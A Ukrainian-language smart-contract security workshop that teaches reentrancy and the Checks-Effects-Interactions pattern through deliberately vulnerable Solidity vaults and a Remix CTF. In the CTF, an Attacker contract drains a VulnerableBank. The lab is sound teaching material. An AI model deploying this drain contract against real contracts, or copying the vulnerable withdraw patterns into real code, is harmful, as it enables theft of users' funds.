---
title: "Практикум p01. Безпека (CEI, reentrancy)"
type: workshop
phase: Edge-Cases
prerequisites:
  - "Case Studies"
---

# Практикум p01. Розслідування: стейт-машини, інваріанти та дренінг

> **Декларація курсу.** Академічна доброчесність та авторство матеріалів - у [DISCLAIMER.md](../DISCLAIMER.md).

[Попереднє: Практикум p00](p00_remix_solidity_basics.md) | [Зміст курсу](../index.md) | [Case Studies](../case_studies.md) | [Далі: Практикум p02](p02_nft_erc721.md)

---

> **Службова записка аудитора:**
> Ви щойно завершили вивчення The DAO Hack, де проєкт втратив близько 60 млн USD через запізнення запису в стан контракту. Тепер переходимо до коду в режимі інженерного слідчого: дослідимо контракти-пастки, щоб навчитися виявляти "вікна десинхронізації", які призводять до виведення коштів у Web3.

**Мета:** навчитися читати смарт-контракти як аудитор безпеки; перестати мислити поверхневими шаблонами та фіксувати патерн Checks-Effects-Interactions (CEI) як захист інваріанта стейт-машини.

---

## Питання для обговорення

1. Що таке "стейт-машина" (State Machine) в контексті Ethereum?
2. Як ви розумієте термін "інваріант безпеки"? (Підказка: істина, яка має зберігатися *до* і *після* транзакції.)

---

## 1. Логічна суперечність: Invariant та CEI

Часто Reentrancy сприймають лише як "зовнішній виклик, який повторно заходить у функцію". З погляду аудиту безпеки це насамперед **порушення інваріанта**.

Інваріант фінансового контракту полягає в тому, що **внутрішній стан бази даних повинен математично збігатися з фактичним балансом (реальністю)**.

> **Аналогія з банкоматом:**
> Уявіть банкомат, який перевіряє баланс, 1) видає купюри (`Interaction`), і лише після того, як клієнт забрав готівку, 2) списує суму з електронного рахунку (`Effect`).
>
> Якщо в момент видачі готівки клієнт встигне через онлайн-банкінг або інший банкомат ще раз зняти ту саму суму, база даних підтвердить наявність коштів. *Реальність* (готівка вже видана) розійшлася з *даними стейт-машини банку*. Саме тому оновлення балансу завжди має відбуватися **до** передачі коштів.

Патерн **Checks-Effects-Interactions (CEI)** - це не стилістична вимога, а гарантія дотримання інваріанта:

- **Checks:** перевірка умов (чи достатньо коштів на балансі).
- **Effects:** оновлення стейт-машини (зменшення балансу - фіксація реальності).
- **Interactions:** передача керування зовнішньому світу (відправка ETH або виклик іншого контракту).

**Логічна суперечність виникає**, коли `Interaction` відбувається раніше, ніж завершився `Effect`. У цей момент стейт-машина контракту стверджує, що в користувача все ще є повний баланс, хоча кошти вже передано. Це вікно десинхронізації (State Desynchronization) і стало першопричиною The DAO Hack, розібраного в [case_studies.md](../case_studies.md).

```mermaid
sequenceDiagram
    participant User as Attacker Contract
    participant Contract as Vulnerable Vault
    participant State as Local State Machine

    User->>Contract: 1. withdraw()
    Contract->>State: 2. Check: balances[User] > 0
    State-->>Contract: True (Баланс є)

    rect rgb(255, 200, 200)
        Note left of State: ВІКНО ДЕСИНХРОНІЗАЦІЇ<br/>Реальність (ETH пішли) не<br/>збігається зі Станом
        Contract->>User: 3. Interaction: Transfer ETH (call)

        User->>Contract: 4. fallback() -> Повторний withdraw()
        Contract->>State: 5. Check: balances[User] > 0
        State-->>Contract: True (Стан ще не оновлений)
        Contract->>User: 6. Interaction: Transfer ETH (Знову)
    end

    Contract->>State: 7. Effect: balances[User] = 0 (Занадто пізно)
```

> **Інтерактивна візуалізація:** відкрийте в браузері [dao_trace_visualizer.html](dao_trace_visualizer.html) для інтерактивного завдання. Там показано симуляцію EVM-логу під час злому The DAO: знайдіть і виберіть виклик, у якому хакер здійснив повторний вхід (Reentrancy).

---

## 2. Аналітика вразливого коду (практикум)

> **Золоте правило аудитора - малювати стани:**
> Не намагайтеся втримати зміну балансів у голові. Малюйте дві лінії: реальний баланс проти локального стану смарт-контракту. Щойно лінії розходяться, ви бачите вразливість.
>
> ```text
> Час виконання транзакції ----------------------------------------->
>
>                            Interaction           Effect
>                            (Відправка ETH)       (balances[User]=0)
>                                 |                     |
> 1. Реальний баланс ETH : 100 ---- 0 ------------------ 0
>                                 |                     |
> 2. Запис у змінній     : 100 ---- 100 (Вразливо!) ---- 0
>                                 |                     |
>                                 +-- Вікно можливостей +
>                                     (Reentrancy)
> ```

У цьому розділі ваше завдання - читати код як аудитор смарт-контрактів. Нижче наведено **три контракти-пастки (honeypots)**, які на перший погляд виглядають захищеними, але містять логічні вразливості.

### Honeypot A: ілюзія безпечного виклику

**Завдання:** проаналізуйте код нижче та знайдіть причину, через яку зловмисник може вивести всі кошти з `HiddenReentrancyVault`.

```solidity
contract HiddenReentrancyVault {
    mapping(address => uint) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw(uint _amount) public {
        require(balances[msg.sender] >= _amount, "Insufficient funds");

        // Відправляємо кошти (Interaction)
        (bool success, ) = msg.sender.call{value: _amount}("");
        require(success, "Transfer failed");

        // Виносимо оновлення балансу в допоміжну функцію
        _updateAccounting(msg.sender, _amount);
    }

    function _updateAccounting(address _user, uint _amount) internal {
        // Effect
        balances[_user] -= _amount;
    }
}
```

**Питання для реверс-інжинірингу:**
1. Чи порушується тут патерн CEI? Обґрунтуйте.
2. Що відбудеться, якщо `msg.sender` - це шкідливий смарт-контракт, чия функція `fallback`/`receive` знову викликає `withdraw()`?
3. Яким буде значення `balances[msg.sender]` у момент повторного виклику?
4. **Еволюція атак:** уявіть, що замість відправки ETH контракт передає NFT через `safeTransferFrom` (ERC-721 / ERC-1155). Яку легітимну функцію (хук) використає контракт зловмисника для повторного входу?
5. **Механіка EVM (`transfer` проти `call`):** тут використано `call{value: _amount}("")`, який передає весь доступний газ. Раніше часто використовували `msg.sender.transfer(_amount)` із жорстким лімітом 2300 gas. Що трапиться з атакою за ліміту 2300 gas і чому в сучасному DeFi відмовилися від `transfer()`?

<details markdown="1">
<summary>Відповіді для самоперевірки (Honeypot A)</summary>

1. **Так, порушується.** Функція `_updateAccounting` (`Effect`) викликається *після* передачі ETH (`Interaction`). Винесення запису в окрему внутрішню функцію не змінює порядку виконання.
2. **Reentrancy (повторний вхід).** Оскільки баланс ще не оновлено, повторний виклик `withdraw()` знову проходить перевірку `require`, дозволяючи викачувати ETH, доки в контракті є кошти (у Solidity <0.8; про нюанс Solidity 0.8+ див. міні-кейс наприкінці практикуму).
3. **Початкове значення балансу.** У момент повторного входу код бачить старе значення `balances[msg.sender]`, оскільки списання ще не відбулося.
4. **Хуки стандартів ERC-721 / ERC-1155.** Функції `onERC721Received` або `onERC1155Received`, які стандарт автоматично викликає на контракті-отримувачі.
5. **Газовий ліміт.** 2300 gas вистачає лише на подію (`emit`), але не на запис у storage (`SSTORE`), тому атака через `transfer()` зазвичай падає з `Out of Gas`. Від `transfer()` відмовилися, бо вартість опкодів змінюється під час хардфорків EVM (наприклад, EIP-1884), і ліміт 2300 gas ламає сумісність із проксі-контрактами та мультипідписними гаманцями.

</details>

---

### Honeypot B: оманливий Check

**Завдання:** розробник стверджує, що цей контракт захищений від Reentrancy, бо перевіряє баланс після переказу. Знайдіть логічну діру.

```solidity
contract IllusionVault {
    mapping(address => uint) public balances;
    uint public totalLocked;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
        totalLocked += msg.value;
    }

    function withdraw() public {
        uint amountToWithdraw = balances[msg.sender];
        require(amountToWithdraw > 0, "No balance");

        // Зовнішній виклик (Interaction)
        (bool ok, ) = msg.sender.call{value: amountToWithdraw}("");
        require(ok, "Transfer failed");

        // Пост-перевірка після переказу
        require(balances[msg.sender] == amountToWithdraw, "State mismatch detected?!");
        balances[msg.sender] -= amountToWithdraw;
        totalLocked -= amountToWithdraw;
    }
}
```

**Питання для реверс-інжинірингу:**
1. Чому пост-перевірка `require(balances[msg.sender] == amountToWithdraw, ...)` не усуває архітектурної десинхронізації?
2. Опишіть покроково стан змінної `balances[msg.sender]` при двох послідовних вкладених викликах `withdraw()`.

<details markdown="1">
<summary>Відповіді для самоперевірки (Honeypot B)</summary>

1. **Пост-перевірка спрацьовує запізно.** Під час вкладеного виклику баланс у storage ще дорівнює `amountToWithdraw`, тож внутрішній виклик успішно проходить `require` і відправляє кошти. Хоча зовнішній виклик згодом отримає `revert` під час розгортання стека, у вікні між `Interaction` та `Effect` контракт усе одно перебував у десинхронізованому стані (що відкриває вектор для read-only або cross-function атак).
2. **Трасування стану (при балансі 100):**
   - Виклик 1: `amountToWithdraw = 100`, виконується `Interaction`.
   - Виклик 2 (Reentry): бачить `balances = 100`, проходить `require`, виконується `Interaction`.
   - Виклик 2: `require(100 == 100)` проходить, оновлює `balances = 0`.
   - Повернення у Виклик 1: `balances` уже `0`, локальна `amountToWithdraw` дорівнює `100` -> `require(0 == 100)` викликає `revert`.

</details>

---

### Honeypot C: Read-Only Reentrancy (маніпуляція view-функціями)

> **Що таке пул ліквідності (Liquidity Pool)?**
> Це смарт-контракт, у якому акумулюються кошти користувачів для автоматичного обміну або кредитування без посередників. Коли постачальник (Liquidity Provider) вносить токени в пул, він отримує **LP-токени** - криптографічну квитанцію на частку пулу.

**Завдання:** у наведеному пулі ліквідності функція `removeLiquidity` захищена модифікатором `nonReentrant`, тому класичний повторний вхід у неї неможливий. Проте зовнішній DeFi-протокол покладається на `view`-функцію `getVirtualPrice()`, щоб оцінювати заставу в LP-токенах.

Знайдіть, як зловмисник може змусити `getVirtualPrice()` тимчасово повертати **спотворену ціну** під час виконання транзакції.

```solidity
import "@openzeppelin/contracts/security/ReentrancyGuard.sol";

contract ReadOnlyPool is ReentrancyGuard {
    uint public totalLiquidity;
    uint public totalSupply; // кількість випущених LP-токенів

    // Функція, яку викликають інші контракти для оцінки вартості
    function getVirtualPrice() public view returns (uint) {
        if (totalSupply == 0) return 0;
        return (totalLiquidity * 1e18) / totalSupply;
    }

    function removeLiquidity(uint _lpTokens) public nonReentrant {
        require(_lpTokens > 0, "Zero tokens");

        // 1. Обчислюємо частку ETH для користувача
        uint ethToReturn = (_lpTokens * totalLiquidity) / totalSupply;

        // 2. Спалюємо LP-токени (Effect 1)
        totalSupply -= _lpTokens;

        // 3. Відправляємо ETH (Interaction)
        (bool success, ) = msg.sender.call{value: ethToReturn}("");
        require(success, "Transfer failed");

        // 4. Оновлюємо загальну ліквідність (Effect 2)
        // ВРАЗЛИВІСТЬ: цей Effect відбувається ПІСЛЯ Interaction
        totalLiquidity -= ethToReturn;
    }
}
```

**Питання для реверс-інжинірингу:**

1. **Матриця станів (заповніть пропуски):** у пулі 100 LP-токенів, забезпечених 100 ETH. Зловмисник знімає свої 50 LP-токенів.

| Етап транзакції | `totalSupply` | `totalLiquidity` | `getVirtualPrice()` |
| :--- | :---: | :---: | :---: |
| **A.** До виклику `removeLiquidity(50)` | 100 | 100 | 1.0 (ETH) |
| **B.** Одразу після спалювання LP (Effect 1) | `___` | `___` | `___` |
| **C.** Під час `msg.sender.call` (вікно десинхронізації) | `___` | `___` | `___` |
| **D.** Транзакція завершилась (Effect 2) | `___` | `___` | `___` |

2. Дивлячись на **Рядок C**: якщо зовнішня кредитна платформа запитає ціну LP-токена *саме під час fallback-виклику зловмисника*, яку спотворену ціну вона отримає і як це дозволить викрасти кошти?
3. Покажіть, що перенесення `totalLiquidity -= ethToReturn` **до** `msg.sender.call` (суворий CEI) повністю усуває збій у Рядку C.

<details markdown="1">
<summary>Відповіді для самоперевірки (Honeypot C)</summary>

1. **Матриця станів:**
   - **B:** `totalSupply = 50`, `totalLiquidity = 100`, `getVirtualPrice() = 2.0`.
   - **C:** ті самі значення (`50`, `100`, `2.0`) - ETH уже пішли, але `totalLiquidity` ще не зменшено.
   - **D:** `totalSupply = 50`, `totalLiquidity = 50`, `getVirtualPrice() = 1.0`.
2. **Маніпуляція ціною:** зовнішня платформа побачить ціну `2.0` замість `1.0`. У своєму `receive()` зловмисник звертається до кредитного протоколу, вносить LP-токени як заставу і позичає вдвічі більше активів, ніж вони реально варті.
3. **Захист через CEI:** якщо виконати `totalLiquidity -= ethToReturn` до `call`, то на кроці C співвідношення дорівнюватиме `50 / 50 = 1.0`. Стейт-машина залишається узгодженою в кожній точці виконання.

</details>

---

## 3. Інструментарій автоматичного пошуку (Static Analysis & Formal Verification)

Уміння виявляти помилки очима є базовим, але в промисловому аудиті обов'язково використовують автоматизовані інструменти:

1. **Статичний аналіз (наприклад, Slither):** парсить абстрактне синтаксичне дерево (AST) і будує графи потоку керування (Control Flow Graphs, CFG). Аналізатор шукає шляхи виконання, де запис у змінну стану (`Effect`) розташований після `CALL` або зовнішнього хука (`Interaction`), і сигналізує про потенційний Reentrancy.
2. **Формальна верифікація (Certora, Halmos):** переводить контракт у набір математичних аксіом. Аудитор задає **інваріант** (наприклад, `totalLiquidity` і `totalSupply` узгоджені перед будь-яким зовнішнім викликом), а автоматичний доводжувач (Prover) перевіряє всі досяжні стани EVM. Якщо існує бодай один шлях порушення інваріанта, інструмент повертає контрприклад.

---

## 4. Практика: однокліковий CTF у Remix IDE (дренінг контракту)

Нижче наведено готовий сценарій із контрактом-жертвою (`VulnerableBank`) та контрактом-атакуючим (`Attacker`). Спочатку виконайте атаку, а потім усуньте вразливість, перемістивши один рядок коду.

### Завдання 1: експлуатація вразливості
1. Відкрийте [Remix IDE](https://remix.ethereum.org/), створіть файл `CTF.sol` і вставте код нижче.
2. Скомпілюйте файл (`0.8.x`).
3. На вкладці **Deploy & Run** задеплойте `VulnerableBank`, передавши йому **10 ETH** (`Value: 10 Ether`).
4. Скопіюйте адресу `VulnerableBank` і задеплойте `Attacker`, передавши цю адресу в конструктор.
5. Викличте `attack()` у контракті `Attacker`, прикріпивши **1 ETH** (`Value: 1 Ether`).
6. Перевірте `getBankBalance()` (стане `0`) і `getStolenBalance()` (стане `11 ETH`): стартовий 1 ETH дозволив вивести весь баланс банку за одну транзакцію.

### Завдання 2: виправлення
Поверніться до `VulnerableBank` і **змініть розташування одного рядка коду**, щоб відновити порядок Checks-Effects-Interactions (CEI). Передеплойте обидва контракти й переконайтеся, що `attack()` більше не виводить чужі кошти.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// Контракт-жертва
contract VulnerableBank {
    mapping(address => uint) public balances;

    constructor() payable {}

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() public {
        uint amount = balances[msg.sender];
        require(amount > 0, "No funds");

        // Interaction
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success, "Transfer failed");

        // Effect (вразливе місце: стан оновлюється занадто пізно)
        balances[msg.sender] = 0;
    }

    function getBankBalance() public view returns (uint) {
        return address(this).balance;
    }
}

// Контракт-атакуючий
contract Attacker {
    VulnerableBank public target;

    constructor(address _target) {
        target = VulnerableBank(_target);
    }

    function attack() public payable {
        require(msg.value >= 1 ether, "Need 1 ETH to attack");
        target.deposit{value: 1 ether}();
        target.withdraw();
    }

    // Викликається щоразу, коли банк надсилає ETH
    receive() external payable {
        // Поки в банку є кошти, повторно викликаємо withdraw() до списання нашого балансу
        if (address(target).balance >= 1 ether) {
            target.withdraw();
        }
    }

    function getStolenBalance() public view returns (uint) {
        return address(this).balance;
    }
}
```

---

## Контрольні питання

1. **Що таке Reentrancy з погляду архітектури локальної стейт-машини?**
   <details markdown="1">
   <summary>Еталонна відповідь</summary>

   Reentrancy - це експлуатація десинхронізованого стану. Вона виникає, коли контракт передає керування (`Interaction`) іншому контракту до того, як оновив власні змінні стану (`Effects`). Атакуючий використовує застарілий стан для повторного виклику функцій.
   </details>

2. **Як патерн Checks-Effects-Interactions (CEI) запобігає цій маніпуляції?**
   <details markdown="1">
   <summary>Еталонна відповідь</summary>

   CEI гарантує, що контракт синхронізує свою стейт-машину з реальністю (`Effects`: баланс уже зменшено) *до* передачі керування зовнішньому коду (`Interactions`: виконання `call`). Якщо атакуючий намагається увійти повторно, він потрапляє на вже оновлений стан і не проходить `Checks`.
   </details>

3. **Чи гарантує модифікатор `nonReentrant` (OpenZeppelin) відсутність логічних вразливостей?**
   <details markdown="1">
   <summary>Еталонна відповідь</summary>

   Ні. `nonReentrant` працює як м'ютекс, блокуючи повторний вхід у захищені ним функції, але не виправляє десинхронізацію стану. Якщо інваріант порушено під час `Interaction`, сторонні контракти все одно можуть прочитати хибний стан через `view`-функції (Read-Only Reentrancy) або інші незахищені функції (Cross-Function Reentrancy).
   </details>

---

## Інженерний міні-кейс (1 бал): ілюзія вразливості ("Reverse Honeypot")

Вам передали на аудит контракт на **Solidity 0.8.0+**, де розробник проігнорував `nonReentrant` і порушив CEI, поставивши `Interaction` перед `Effect`:

```solidity
pragma solidity ^0.8.0;

contract AccidentalProtectionVault {
    mapping(address => uint) public balances;

    function withdraw(uint amount) public {
        // Checks
        require(balances[msg.sender] >= amount, "No funds");

        // Interactions (зовнішній виклик до оновлення стану)
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success, "Transfer failed");

        // Effects (оновлення балансу після переказу)
        balances[msg.sender] -= amount;
    }
}
```

**Питання:** на перший погляд контракт класично вразливий до дренінгу, як у The DAO. Проте будь-яка спроба класичного вкладеного Reentrancy на цей контракт завершиться повним відкатом (`revert`). Поясніть, чому саме цей код у Solidity 0.8+ блокує класичний дренінг (зверніть увагу на поведінку арифметики під час розгортання стека викликів).

<details markdown="1">
<summary>Еталонна відповідь</summary>

Причина - вбудований захист від арифметичного переповнення (overflow/underflow) у **Solidity 0.8+**. Під час класичної атаки:
1. Вкладений виклик проходить `require`, відправляє ETH і виконує `balances[msg.sender] -= amount`, обнуляючи баланс (`0`).
2. Коли стек викликів повертається до зовнішнього виклику, той знову виконує `balances[msg.sender] -= amount`.
3. Оскільки баланс уже дорівнює `0`, операція `0 - amount` викликає **panic error (underflow)**, і EVM відкочує всю транзакцію.

Проте це не захищає від Read-Only або Cross-Function атак, тому порушувати CEI все одно неприпустимо.

</details>

---

## Підсумкова таблиця: стейт-машини, вразливості та захист (CEI)

| Концепт / пастка | Суть проблеми | Правильне рішення / захист |
| :--- | :--- | :--- |
| **Золоте правило CEI** (*Checks-Effects-Interactions*) | Контракт передає кошти (`Interaction`) раніше, ніж оновлює внутрішній стан (`Effect`). | 1. Checks (перевірка балансу); 2. Effects (зменшення балансу); 3. Interactions (відправка ETH). |
| **Honeypot A** (*Класичний Reentrancy / The DAO*) | Зовнішній `call` відбувається до оновлення балансу; контракт атакуючого через `receive`/`fallback` повторно викликає `withdraw()`. | Перенести оновлення стану (`balances[msg.sender] = 0`) вище рядка відправки коштів. |
| **Honeypot B** (*Оманливий Check*) | Пост-перевірка `require` після `call` не усуває вікна десинхронізації під час виконання вкладених викликів. | Відмовитися від пост-перевірок на користь суворого CEI до зовнішніх викликів. |
| **Honeypot C** (*Read-Only Reentrancy*) | `nonReentrant` блокує повторний вхід у `removeLiquidity`, але `totalLiquidity` оновлюється після `call`, спотворюючи `getVirtualPrice()`. | Оновлювати всі змінні стану (`totalSupply` і `totalLiquidity`) до зовнішнього виклику. |
| **Reverse Honeypot** (*Solidity 0.8+ underflow*) | Контракт порушує CEI, але при вкладеному відніманні `balances[msg.sender] -= amount` падає з underflow і відкочує транзакцію. | Не покладатися на побічний ефект underflow - дотримуватися CEI, щоб уникнути Read-Only та Cross-Function атак. |

> **Головний висновок для розробника:** модифікатор `nonReentrant` - лише додатковий рівень захисту. Основне правило безпеки - повна синхронізація локального стану контракту до будь-якої передачі керування зовнішнім адресам.
